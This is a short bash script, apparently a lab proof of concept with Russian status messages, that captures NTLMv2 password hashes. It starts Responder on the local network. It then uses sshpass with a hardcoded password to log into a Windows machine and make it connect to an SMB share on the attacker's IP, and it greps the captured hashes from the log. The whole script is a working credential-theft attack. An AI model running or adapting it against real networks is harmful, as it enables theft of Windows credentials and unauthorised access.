#!/bin/bash
echo "[*] Запускаем Responder в фоне..."
sudo python3 Responder/Responder.py -I en0 -i 192.168.0.154 -v > proof/responder-output.txt 2>&1 &
RESP_PID=$!

echo "[*] Ждем 5 секунд для инициализации Responder..."
sleep 5

echo "[*] Триггерим SMB-запрос с Windows (пароль: 123)..."
sshpass -p "123" ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no -o StrictHostKeyChecking=no пк@192.168.0.189 "cmd.exe /c \"dir \\\\192.168.0.154\\share\"" || echo "SSH command failed, but that's okay if Responder caught the hash"

echo "[*] Ждем 3 секунды для записи хеша..."
sleep 3

echo "[*] Останавливаем Responder..."
sudo kill $RESP_PID

echo "[*] Результат Responder:"
cat proof/responder-output.txt | grep -i "NTLMv2" -A 2
